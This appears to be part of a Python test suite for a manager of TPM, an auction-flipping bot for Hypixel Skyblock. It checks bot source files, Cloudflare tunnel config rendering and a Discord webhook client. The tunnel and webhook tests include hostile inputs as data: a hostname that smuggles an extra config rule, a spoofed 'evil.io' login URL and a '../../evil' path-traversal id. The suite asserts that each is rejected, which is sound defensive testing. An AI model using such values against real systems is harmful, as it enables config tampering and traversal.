                      (self.TPM / "test" / "compat.test.js").read_text(encoding="utf-8"))
        self.assertIn("Minecraft %s" % version, script)

    def test_two_starting_at_once_do_not_trip_over_the_logs_folder(self):
        # CI runs TPM's test files side by side in one folder; each loads the logger.
        logger = (self.TPM / "logger.js").read_text(encoding="utf-8")
        self.assertIn("fs.mkdirSync(directoryPath, { recursive: true });", logger)
        self.assertNotIn("if (!fs.existsSync(directoryPath))", logger)

    def test_node_checks_run_before_every_build(self):
        checks = (self.TPM / "test" / "compat.test.js").read_text(encoding="utf-8")
        for needed in ["require('node:test')", "createSerializer", "'window_click'", "'update_sign'",
                       "compat.nbtOf", "compat.windowTitle", "compat.itemKind", "compat.reasonText"]:
            self.assertIn(needed, checks, needed)
        build = (support.REPO / ".github" / "actions" / "build-tpm" / "action.yml").read_text()
        self.assertLess(build.index("node --test"), build.index("@yao-pkg/pkg"))   # a failing check stops the build
        package = json.loads((self.TPM / "package.json").read_text())
        for name in ("minecraft-protocol", "prismarine-registry"):
            self.assertIn(name, package["devDependencies"])

    def test_statistics_line_is_the_one_the_scheduler_reads(self):
        import re

        source = (self.TPM / "TPM-bot" / "Telemetry.js").read_text(encoding="utf-8")
        template = re.search(r"logmc\(`([^`]*)`\)", source).group(1)
        self.assertEqual(template, "§6[§bTPM§6] §8Stats ${ign} tps=${tps} lag=${lag}")
        for tps, lag in (("19.98", "3"), ("?", "0"), ("20.00", "1250")):
            printed = re.sub("§.", "", template).replace("${ign}", "Notch").replace("${tps}", tps).replace("${lag}", lag)
            self.assertEqual(netstat.Monitor().feed(detectors.clean_line(printed)), "telemetry", printed)
        ahbot = (self.TPM / "TPM-bot" / "AhBot.js").read_text(encoding="utf-8")
        self.assertIn("require('./Telemetry.js')", ahbot)
        self.assertEqual(ahbot.count("startTelemetry(bot, ign);"), 1)
        # it must never be able to take the bot down with it
        self.assertIn("} catch (e) {", source)
        self.assertNotIn("process.exit", source)
        self.assertNotIn("throw ", source)

    def test_flipping_line_is_the_one_the_scheduler_reads(self):
        import re

        from nijasc_tpm import flipclock

        source = (self.TPM / "TPM-bot" / "Telemetry.js").read_text(encoding="utf-8")
        template = re.search(r"say\(`([^`]*Flipping[^`]*)`\)", source).group(1)
        self.assertEqual(template, "§6[§bTPM§6] §8Flipping ${ign} ${now ? 'on' : 'off'}")
        for word, flipping in (("on", True), ("off", False)):
            printed = re.sub("§.", "", template).replace("${ign}", "Notch").replace("${now ? 'on' : 'off'}", word)
            self.assertEqual(flipclock.parse(detectors.clean_line(printed)), ("Notch", flipping), printed)
        # the state machine tells the moment it changes, and the timing starts with every bot
        manager = (self.TPM / "TPM-bot" / "StateManager.js").read_text(encoding="utf-8")
        self.assertIn("try { this.onChange(newState); } catch (e) {", manager)
        ahbot = (self.TPM / "TPM-bot" / "AhBot.js").read_text(encoding="utf-8")
        self.assertEqual(ahbot.count("trackFlipping(bot, ign, state, coflSocket);"), 1)
        self.assertLess(ahbot.index("const coflSocket = new CoflWs(ign, bot);"), ahbot.index("trackFlipping(bot, ign, state, coflSocket);"))
        checks = (self.TPM / "test" / "telemetry.test.js").read_text(encoding="utf-8")
        for needed in ("require('../TPM-bot/StateManager.js')", "trackFlipping(bot, 'Notch', state, cofl,", "'[TPM] Flipping Notch on'"):
            self.assertIn(needed, checks, needed)

    def test_on_hold_nothing_is_bought(self):
        # Selling out must not spend what it earns: on hold a flip is let go where it arrives,
        # and where one was queued before. The hold is read before anything that could buy.
        buy = (self.TPM / "TPM-bot" / "AutoBuy.js").read_text(encoding="utf-8")
        arrives = buy.index("ws.on('flip', (data) => {")
        self.assertEqual(buy[arrives:].split("\n")[1].strip(), "if (state.hold) return;//nijasc-tpm: on hold nothing is bought (Hold.js). The flip is let go.")
        self.assertLess(buy.index("if (state.hold) return;"), buy.index("bot.chat(`/viewauction ${auctionID}`)"))
        for queued in ('case "buying": {', 'case "externalBuying": {'):
            after = buy[buy.index(queued):].split("\n")[1].strip()
            self.assertTrue(after.startswith("if (this.state.hold) {"), (queued, after))
        bot = (self.TPM / "TPM-bot" / "AhBot.js").read_text(encoding="utf-8")
        self.assertIn("state.hold = readHold(bot.username || ign);", bot)
        self.assertLess(bot.index("state.hold = readHold("), bot.index("new AutoBuy("))
        self.assertLess(bot.index("state.hold = readHold("), bot.index("trackFlipping(bot, ign, state, coflSocket);"))
        self.assertIn("this.panel = new Panel(bot, bot.username || ign, state, relist, coflSocket, island);", bot)     # the same name
        hold = (self.TPM / "TPM-bot" / "Hold.js").read_text(encoding="utf-8")
        for needed in ("return Boolean(data && data.hold === true);", "fs.renameSync(temporary, file);", ".replace(/[^A-Za-z0-9_]/g, '_')"):
            self.assertIn(needed, hold, needed)
        self.assertIn("if (state.hold) return false;", (self.TPM / "TPM-bot" / "Telemetry.js").read_text(encoding="utf-8"))
        panel_js = (self.TPM / "TPM-bot" / "Panel.js").read_text(encoding="utf-8")
        self.assertIn("if (action === 'hold') return this.hold(words);", panel_js)
        self.assertLess(panel_js.index("if (!writeHold(this.name, on, this.holdFolder)) {"), panel_js.index("this.state.hold = on;"))
        for name in ("hold.test.js", "panel.test.js"):
            self.assertIn("readHold(", (self.TPM / "test" / name).read_text(encoding="utf-8"), name)

    def test_the_screen_only_reads(self):
        # What is on the bot's screen is written down for the dashboard's pictures. That part
        # of TPM must never touch the game: it does not click, type, open or close anything.
        screen = (self.TPM / "TPM-bot" / "Screen.js").read_text(encoding="utf-8")
        for forbidden in ("betterClick", "betterWindowClose", ".chat(", "sendChat", "clickSlot", "writeSign", "state.set", "_client",
                          "process.exit", "throw "):
            self.assertNotIn(forbidden, screen, forbidden)
        for needed in ("bot.on('message', this.onMessage);", "position === 'game_info'", "fs.renameSync(temporary, this.file);",
                       "`screen-${String(name).replace(/[^A-Za-z0-9_]/g, '_')}.json`"):
            self.assertIn(needed, screen, needed)
        panel_js = (self.TPM / "TPM-bot" / "Panel.js").read_text(encoding="utf-8")
        self.assertIn("this.screen = new Screen(bot, this.name, itemView, { state: state, folder: options.folder });", panel_js)
        self.assertIn("if (action === 'screenshot') {", panel_js)
        self.assertIn("if (this.screen && (this.data.purse !== null || this.data.inventory)) this.screen.write();", panel_js)
        checks = (self.TPM / "test" / "screen.test.js").read_text(encoding="utf-8")
        for needed in ("require('../TPM-bot/Screen.js')", "made.command('screenshot')", "'screen-Tester.json'"):
            self.assertIn(needed, checks, needed)

    def test_coflnet_verification_bid(self):
        verify = (self.TPM / "TPM-bot" / "Verify.js").read_text(encoding="utf-8")
        # it understands the same request the scheduler shows on the dashboard
        line = "[Coflnet]: You connected from an unknown account. Please verify that you are indeed Notch by bidding 868 on a random auction."
        event = detectors.detect(line)
        self.assertEqual((event.kind, event.code), (detectors.COFL_VERIFY, "868"))
        self.assertIn(r"Please verify that you are indeed (\w{1,16}) by bidding (\d{1,6}) on a random auction", verify)
        # the amount is checked in the menu and in the confirmation before each click
        self.assertLess(verify.index("shown[0] !== code"), verify.index("bot.betterClick(29)"))
        self.assertLess(verify.index("named.some((value) => value !== code)"), verify.index("bot.betterClick(11)"))
        self.assertIn("const MAX_BID = 9999;", verify)
        self.assertIn("config.autoVerify !== false", verify)
        self.assertIn('"autoVerify": true,', (self.TPM / "config.js").read_text(encoding="utf-8"))
        ahbot = (self.TPM / "TPM-bot" / "AhBot.js").read_text(encoding="utf-8")
        self.assertEqual(ahbot.count("new CoflVerifier(bot, state, island, coflSocket)"), 1)
        # while it bids, the buying code keeps its hands off the menus
        autobuy = (self.TPM / "TPM-bot" / "AutoBuy.js").read_text(encoding="utf-8")
        self.assertIn("const handsOff = () => state.get() === 'verifying' || state.get() === 'checking';", autobuy)
        # all three menus the buying code acts on: the auction, its confirmation, an auction with bids
        for menu in ("if (windowName === 'BIN Auction View' && state.get() !== 'listing' && !handsOff()) {",
                     "} else if (windowName === 'Confirm Purchase' && !handsOff()) {",
                     "} else if (windowName === 'Auction View' && !handsOff()) {"):
            self.assertIn(menu, autobuy, menu)
        self.assertTrue((self.TPM / "test" / "verify.test.js").exists())
        build = (support.REPO / ".github" / "actions" / "build-tpm" / "action.yml").read_text()
        self.assertIn('"$GITHUB_WORKSPACE"/tpm/test/*.test.js', build)

    def test_flip_line_is_the_one_the_scheduler_reads(self):
        import re

        source = (self.TPM / "TPM-bot" / "MessageHandler.js").read_text(encoding="utf-8")
        self.assertIn("return parts.length ? `Flip ${kind} ${parts.join(' ')}` : null;", source)
        self.assertIn("if (text) logmc(`§6[§bTPM§6] §8${text}`);", source)
        template = "§6[§bTPM§6] §8Flip ${kind} ${parts.join(' ')}"
        for part in ["parts.push(`tag=${tag}`)", "parts.push(`auction=${auction}`)", "parts.push(`${key}=${number}`)",
                     "parts.push(`name=${name}`)", "parts.push(`finder=${finder}`)",
                     "for (const key of ['price', 'target', 'profit', 'paid', 'real', 'held', 'cuts'])",
                     "/^[A-Z0-9_:-]{1,60}$/.test(tag)", "/^[0-9a-f]{32}$/.test(auction)", "/^[A-Za-z0-9_]{1,24}$/.test(finder)",
                     "/^[A-Za-z0-9_.%-]{1,200}$/.test(name)"]:
            self.assertIn(part, source, part)
        self.assertEqual(source.count("flipLine('bought', "), 1)
        # sales go through one place, which asks the ledger what the item cost
        self.assertEqual(source.count("this.reportSale('sold', "), 1)
        self.assertIn("this.ledger.sold({ uuid: uuid, name: name, price: price })", source)
        self.assertLess(source.index("this.reportSale('sold', "), source.index("if (!this.relist.getGottenReady()) return;\n                this.updateSold();"))
        ahbot = (self.TPM / "TPM-bot" / "AhBot.js").read_text(encoding="utf-8")
        self.assertIn("relist.onLateSale = (name, price, itemUuid) => webhook.reportSale('collected', name, price, '', null, itemUuid);", ahbot)
        relist = (self.TPM / "TPM-bot" / "RelistHandler.js").read_text(encoding="utf-8")
        self.assertIn("this.ledger.listed({", relist)
        self.assertIn("if (this.onLateSale) this.onLateSale(itemName, soldFor, this.getItemUuid(auction));", relist)
        # the fees TPM counts with are Hypixel's
        ledger = (self.TPM / "TPM-bot" / "Ledger.js").read_text(encoding="utf-8")
        self.assertIn("const rate = price < 10_000_000 ? 0.01 : (price < 100_000_000 ? 0.02 : 0.025);", ledger)
        self.assertIn("return Math.max(1_000_000, Math.round(price * 0.99));", ledger)
        for forbidden in ("betterClick", "bot.chat", "queueAdd", "_client"):
            self.assertNotIn(forbidden, ledger, forbidden)                 # it only counts
        printed = re.sub("§.", "", template).replace("${kind}", "bought").replace(
            "${parts.join(' ')}", "tag=HYPERION auction=%s price=900 target=1200 profit=250" % ("a" * 32))
        book = stats.Stats()
        book.feed("You purchased Hyperion for 900 coins!", ["Notch"])
        self.assertTrue(book.feed_flip(detectors.clean_line(printed)))
        self.assertEqual((book.recent[-1]["tag"], book.recent[-1]["profit"]), ("HYPERION", 250))

    def test_dashboard_commands_exist_in_tpm(self):
        panel_js = (self.TPM / "TPM-bot" / "Panel.js").read_text(encoding="utf-8")
        for action in ("refresh", "relist", "sell", "cut"):
            self.assertIn("if (action === '%s') return await this." % action, panel_js)
        # a price is only cut through the one calculation that knows the limits
        self.assertEqual(panel_js.count("planCut("), 3)
        ledger = (self.TPM / "TPM-bot" / "Ledger.js").read_text(encoding="utf-8")
        for rule in ["if (price < 500) return { skip: 'it would be cheaper than 500 coins' };",
                     "if (entry.paid === null || entry.paid === undefined) return { skip: 'what it cost is not known' };",
                     "const left = collected(price) - listingFee(price) - entry.fees - entry.paid;",
                     "if (!(percent > 0 && percent <= 50)) return { skip: 'the cut is not between 0 and 50 percent' };"]:
            self.assertIn(rule, ledger, rule)
        self.assertIn('"afterHours": 0,', (self.TPM / "config.js").read_text(encoding="utf-8"))      # off until asked for
        self.assertIn("if (!back) {", panel_js)                                                       # nothing is listed that did not come back
        ahbot = (self.TPM / "TPM-bot" / "AhBot.js").read_text(encoding="utf-8")
        self.assertIn('case "/nt"://nijasc-tpm', ahbot)
        self.assertEqual(ahbot.count("new Panel(bot, bot.username || ign, state, relist, coflSocket, island)"), 1)
        index = (self.TPM / "index.js").read_text(encoding="utf-8")
        # the scheduler puts the account's full name in front; that has to work with one account and with several
        self.assertIn("askPrefix = getIgns().find(name => name.toLowerCase() === prefix)", index)
        self.assertIn("args[0].toLowerCase() === String(getIgns()[0]).toLowerCase()) args.shift();", index)
        instance = (support.REPO / "nijasc_tpm" / "instance.py").read_text(encoding="utf-8")
        self.assertIn('self.write_input("%s %s" % (account, command), limit=1200)', instance)
        # what must never be sold or left hanging
        for needle in ["const NEVER_SOLD = ['SKYBLOCK_MENU', 'BOOSTER_COOKIE'];", "const MIN_PRICE = 500;", "if (/soulbound/i.test(text)) return 'soulbound';",
                       "if (view.count > 1) return 'a stack (sell it by hand)';", "const STUCK_AFTER = 120000;",
                       "if (state.get() === 'checking') state.set(null);"]:
            self.assertIn(needle, panel_js, needle)
        config = (self.TPM / "config.js").read_text(encoding="utf-8")
        for key in ('"sellInventoryKeep": [],', '"panelRefreshMinutes": 30,'):
            self.assertIn(key, config)
        relist = (self.TPM / "TPM-bot" / "RelistHandler.js").read_text(encoding="utf-8")
        self.assertIn("if (relistExpired || this.forceRelist.delete(itemUuid)) {", relist)
        self.assertNotIn("console.log(", relist)

    def test_menus_can_be_recorded_for_the_checks(self):
        recorder = (self.TPM / "TPM-bot" / "Recorder.js").read_text(encoding="utf-8")
        # recording reads; the one thing it sends is the command it was given
        self.assertEqual(recorder.count("bot.chat("), 1)
        for forbidden in ("betterClick", "clickSlot", "queueAdd", "editSign"):
            self.assertNotIn(forbidden, recorder, forbidden)
        self.assertIn("if (state.get() === 'checking') state.set(null);", recorder)
        self.assertIn("const data = scrub(snapshot(window, now), this.name);", recorder)      # the bot's own name is taken out
        panel_js = (self.TPM / "TPM-bot" / "Panel.js").read_text(encoding="utf-8")
        self.assertIn("if (action === 'record' && this.recorder) {", panel_js)
        self.assertIn('"recordMenus": false,', (self.TPM / "config.js").read_text(encoding="utf-8"))
        # every recording in test/menus is checked, and the example says what it is
        menus = self.TPM / "test" / "menus"
        files = sorted(path.name for path in menus.glob("*.json"))
        self.assertIn("example-manage-auctions.json", files)
        for name in files:
            data = json.loads((menus / name).read_text(encoding="utf-8"))
            self.assertEqual(data["v"], 1, name)
            self.assertEqual(len(data["slots"]), data["inventoryStart"], name)
        self.assertIn("Written by hand", json.loads((menus / "example-manage-auctions.json").read_text(encoding="utf-8"))["note"])
        checks = (self.TPM / "test" / "menus.test.js").read_text(encoding="utf-8")
        self.assertIn("for (const file of FILES) {", checks)

    def test_relist_start_up_check_runs_once(self):
        relist = (self.TPM / "TPM-bot" / "RelistHandler.js").read_text(encoding="utf-8")
        self.assertIn("if (state.get() == 'getting ready' && !this.gettingReady) {\n                    this.gettingReady = true;", relist)
        self.assertIn("profileLore?.find(", relist)

    def test_remote_backend_is_off_unless_configured(self):
        socket = (self.TPM / "TpmSocket.js").read_text(encoding="utf-8")
        text = self.text()
        self.assertNotRegex(text, r"wss?://\d+\.\d+\.\d+\.\d+")           # no address is built in
        self.assertNotIn("104.245.104.234", text)
        self.assertIn("const link = backendAddress();\n        if (!link) return;", socket)
        self.assertEqual(socket.count("new WebSocket("), 1)
        self.assertLess(socket.index("if (!link) return;"), socket.index("new WebSocket("))
        self.assertIn("} else if (batch && backendAddress()) {", socket)      # nothing is queued without one
        self.assertIn('"backend": "",', (self.TPM / "config.js").read_text(encoding="utf-8"))

    def test_folder_is_what_gets_built(self):
        package = json.loads((self.TPM / "package.json").read_text())
        self.assertEqual((package["bin"], package["pkg"]["targets"]), ("index.js", ["node22-linux-x64"]))
        lock = self.TPM / "package-lock.json"
        if lock.exists():       # absent right after package.json changed; CI writes it again
            self.assertEqual(json.loads(lock.read_text())["packages"][""]["dependencies"], package["dependencies"])
        self.assertIn("GNU AFFERO GENERAL PUBLIC LICENSE", (self.TPM / "LICENSE").read_text()[:200])
        self.assertFalse((self.TPM / "node_modules").exists())
        ignore = (self.TPM / ".gitignore").read_text()
        for name in ("node_modules/", "config.json5", "SavedData/"):
            self.assertIn(name, ignore)


class TunnelUnitTests(unittest.TestCase):
    UUID = "0a1b2c3d-1111-2222-3333-444455556666"

    def setUp(self):
        self.home = support.make_home("units")
        self.paths = support.configure(self.home)

    def tearDown(self):
        support.cleanup(self.home)

    def test_config_file(self):
        text = tunnel.render_config(self.UUID, Path("/b/.cloudflared/x.json"), "tpm.example.com", 8717)
        self.assertIn("tunnel: %s" % self.UUID, text)
        self.assertIn('credentials-file: "/b/.cloudflared/x.json"', text)
        self.assertIn("    service: http://127.0.0.1:8717", text)
        self.assertIn("  - service: http_status:404", text)
        for bad_id, bad_host in [("not-a-uuid", "a.example.com"), (self.UUID, "evil.com\n  - service: x"), (self.UUID, "UPPER.example.com")]:
            with self.assertRaises(ValueError):
                tunnel.render_config(bad_id, Path("/x.json"), bad_host, 1)

    def test_plans(self):
        def plan(**changes):
            settings.update(self.paths.settings, changes)
            return tunnel.make_plan(self.paths, settings.load(self.paths.settings)[0])

        self.assertEqual(plan(tunnel="quick", web_enabled=False).mode, "off")
        self.assertEqual(plan(tunnel="quick", web_enabled=True).mode, "quick")
        self.assertTrue(plan(tunnel="token").problem)
        tunnel.update_secrets(self.paths, tunnel_token="t" * 120)
        self.assertEqual(plan(tunnel="token").token, "t" * 120)
        self.assertTrue(plan(tunnel="domain", tunnel_hostname="tpm.example.com").problem)
        tunnel.update_secrets(self.paths, tunnel_id=self.UUID)
        self.assertIn("credentials", plan(tunnel="domain").problem)
        folder = tunnel.cloudflared_dir(self.paths)
        folder.mkdir()
        (folder / (self.UUID + ".json")).write_text("{}")
        self.assertEqual(plan(tunnel="domain").tunnel_id, self.UUID)
        self.assertEqual(os.stat(tunnel.secrets_path(self.paths)).st_mode & 0o777, 0o600)

    def test_token_never_on_the_command_line(self):
        manager = tunnel.TunnelManager.__new__(tunnel.TunnelManager)
        manager.paths = self.paths
        command, environment = manager._command(Path("/bin/cloudflared"), tunnel.Plan("token", 8717, token="s3cr3t" * 20))
        self.assertNotIn("s3cr3t", " ".join(command))
        self.assertEqual(environment["TUNNEL_TOKEN"], "s3cr3t" * 20)
        self.assertEqual(environment["HOME"], str(self.home))

    def test_helpers(self):
        self.assertEqual(tunnel.find_login_url("Please open the following URL\nhttps://dash.cloudflare.com/argotunnel?aud=&callback=https%3A%2F%2Flogin.cloudflareaccess.org%2Fabc\n"),
                         "https://dash.cloudflare.com/argotunnel?aud=&callback=https%3A%2F%2Flogin.cloudflareaccess.org%2Fabc")
        self.assertEqual(tunnel.find_login_url("https://evil.io/argotunnel?x"), "")
        self.assertTrue(tunnel.valid_token("eyJhIjoi" + "A" * 150))
        self.assertFalse(tunnel.valid_token("short"))
        self.assertFalse(tunnel.valid_token("has space " + "A" * 60))


class WebhookClientTests(unittest.TestCase):
    def setUp(self):
        self.discord = support.FakeDiscord()

    def tearDown(self):
        self.discord.close()

    def test_send_edit_and_thread(self):
        hook = webhook.DiscordWebhook(self.discord.url + "?thread_id=77&other=1")
        message_id = hook.send({"content": "hi"})
        self.assertTrue(message_id)
        hook.edit(message_id, {"content": "there"})
        first, second = self.discord.requests
        self.assertIn("wait=true", first["path"])
        self.assertIn("thread_id=77", first["path"])
        self.assertNotIn("other=1", first["path"])
        self.assertEqual(second["method"], "PATCH")
        self.assertTrue(second["path"].split("?")[0].endswith("/messages/" + message_id))
        self.assertIn("nijasc-tpm/", first["agent"])
        with self.assertRaises(webhook.WebhookError):
            hook.edit("../../evil", {})

    def test_errors_are_classified(self):
        hook = webhook.DiscordWebhook(self.discord.url)
        self.discord.fail_next = [(429, {"retry_after": 1.5}), (500, {}), (404, {"message": "Unknown Webhook"}), (400, {"message": "bad"})]
        expected = [(True, 1.5), (True, None), (False, None), (False, None)]
        for retryable, retry_after in expected:
            with self.assertRaises(webhook.WebhookError) as caught:
                hook.send({"content": "x"})
            self.assertEqual(caught.exception.retryable, retryable)
            if retry_after:
                self.assertEqual(caught.exception.retry_after, retry_after)
        dead = webhook.DiscordWebhook("http://127.0.0.1:19/api/webhooks/1/abc", timeout=2)
        with self.assertRaises(webhook.WebhookError) as caught:
            dead.send({})
        self.assertTrue(caught.exception.retryable)


if __name__ == "__main__":
    unittest.main()
